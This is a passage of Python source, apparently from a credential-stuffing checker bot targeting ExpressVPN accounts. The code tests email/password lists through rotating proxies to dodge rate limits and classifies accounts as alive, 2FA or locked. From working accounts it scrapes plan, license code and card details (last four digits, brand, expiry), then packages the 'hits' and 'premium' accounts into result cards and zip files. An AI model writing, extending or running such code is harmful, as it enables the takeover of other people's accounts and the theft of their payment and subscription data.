                 "all egress (retrying, not wrong password).",
                 email)

def _check_web_keycloak(email, password):

    last_infra = "bot_blocked"
    for proxy in _proxy_order():
        kind, payload = _login_once(proxy, email, password)
        if kind == "wrong":
            return _fail("wrong_password",
                         "ExpressVPN email/password doesn't match.",
                         email)
        if kind == "infra":
            last_infra = payload; _mark_bad(proxy); continue
        if kind == "twofa":
            cap = build_capture(email, [], "password ok, email "
                                "OTP required", otp=True)
            return {"alive": True, "verdict": "twofa",
                    "detail": "ExpressVPN password ok but email "
                              "OTP required; plan unknown, not "
                              "stocked.", "email": email,
                    "capture": cap, "token": None}
        if kind == "problem":
            cap = build_capture(email, [], "account problem")
            cap["problem_reason"] = "Account locked/suspended"
            return {"alive": True, "verdict": "problem",
                    "detail": "ExpressVPN account problem.",
                    "email": email, "capture": cap, "token": None}
        s, loc = payload
        objs = _mine_portal(s, loc)
        cap = build_capture(email, objs, "login ok")
        return {"alive": True, "verdict": "alive",
                "detail": "ExpressVPN login ok.", "email": email,
                "capture": cap, "token": None}
    return _fail(last_infra,
                 "ExpressVPN login blocked/rate-limited on all "
                 "egress (retrying, not wrong password).", email)

def check_expressvpn_cookies(cookies, source_name=""):
    return _fail("unsupported",
                 "ExpressVPN cookie check not supported; "
                 "use mail:pass.")
def try_expressvpn_tv_login(code, accounts, session_factory=None):
    return {"ok": False, "verdict": "tv_not_supported",
            "detail": "ExpressVPN TV code login not wired."}

CAPTURE_ROWS = [("Plan", "plan"), ("Expires", "expires"),
 ("Days", "days_left"), ("AutoRenew", "auto_renew"),
 ("Payment", "payment_method"), ("Last4", "card_last4"),
 ("Brand", "card_brand"), ("CardExp", "card_expiry"),
 ("Price", "price"), ("License", "license_code"),
 ("OVPN", "ovpn"), ("PPTP", "pptp"),
 ("Membership", "membership"), ("Status", "subscription_status"),
 ("Premium", "is_premium"), ("Currency", "currency"),
 ("BillingCycle", "billing_cycle"), ("NextBilling", "next_billing"),
 ("OnHold", "on_hold"), ("Expired", "expired"),
 ("Trial", "trial"), ("Cancelled", "cancelled"),
 ("DevicesLimit", "devices_limit"),
 ("Devices", "devices_count"), ("Username", "username"),
 ("Email", "email_masked"), ("EmailVerified", "email_verified"),
 ("Country", "country"), ("MemberSince", "member_since"),
 ("AccountID", "account_id"), ("OTPRequired", "otp_required"),
 ("LoginRoute", "login_route"), ("LiveCheck", "live_check"),
 ("CheckedAt", "checked_at")]
_FREE_NA = {"expires", "days_left", "auto_renew", "price"}
_GROUPS = [("Plan", "crown", "👑",
            ("plan", "expires", "days_left", "auto_renew",
             "payment_method", "card_last4", "card_brand",
             "card_expiry", "price", "license_code", "ovpn",
             "pptp", "membership", "subscription_status",
             "is_premium", "currency", "billing_cycle",
             "next_billing", "on_hold", "expired", "trial",
             "cancelled", "devices_limit", "devices_count")),
 ("Account", "user", "👤",
  ("username", "email_masked", "email_verified", "country",
   "member_since", "account_id", "otp_required")),
 ("Check", "key", "🔑", ("login_route", "live_check",
                         "checked_at"))]
def plain_capture(cap, mailpass=None):
    return sc.plain_capture(cap, CAPTURE_ROWS, _FREE_NA, mailpass)
def format_expressvpn_card(cap, footer=None):
    return sc.format_card(SERVICE, EMOJI, cap, CAPTURE_ROWS,
                          _GROUPS, _FREE_NA, footer)
def format_expressvpn_failure(verdict, detail):
    return sc.format_failure(SERVICE, EMOJI, verdict, detail, CMD)
def format_expressvpn_progress(done, total, hits=0, premium=0,
                               free=0, failed=0, stage="checking",
                               skipped=0, elapsed_s=None,
                               last_hits=None, bad=None, errors=None,
                               on_hold=0, expired=0):
    return sc.format_progress(SERVICE, EMOJI, done, total, hits,
                              premium, free, failed, stage, skipped,
                              elapsed_s=elapsed_s,
                              last_hits=last_hits, bad=bad,
                              errors=errors, on_hold=on_hold,
                              expired=expired)
def format_expressvpn_summary(results, total, meta=None,
                              stopped=None):
    return sc.format_summary(SERVICE, EMOJI, CMD, results, total,
                             meta, stopped)
def render_results_file(results, source_name="", meta=None,
                        stopped=None, total=None):
    return sc.render_results(SERVICE, CAPTURE_ROWS, _FREE_NA,
                             results, source_name, meta, stopped,
                             total)
def build_hits_zip(results, source_name=""):
    return sc.build_zip(SERVICE, CAPTURE_ROWS, _FREE_NA, results,
                        source_name)
def build_premium_zip(results, source_name=""):
    return sc.build_premium_zip(SERVICE, CAPTURE_ROWS, _FREE_NA,
                                results, source_name)
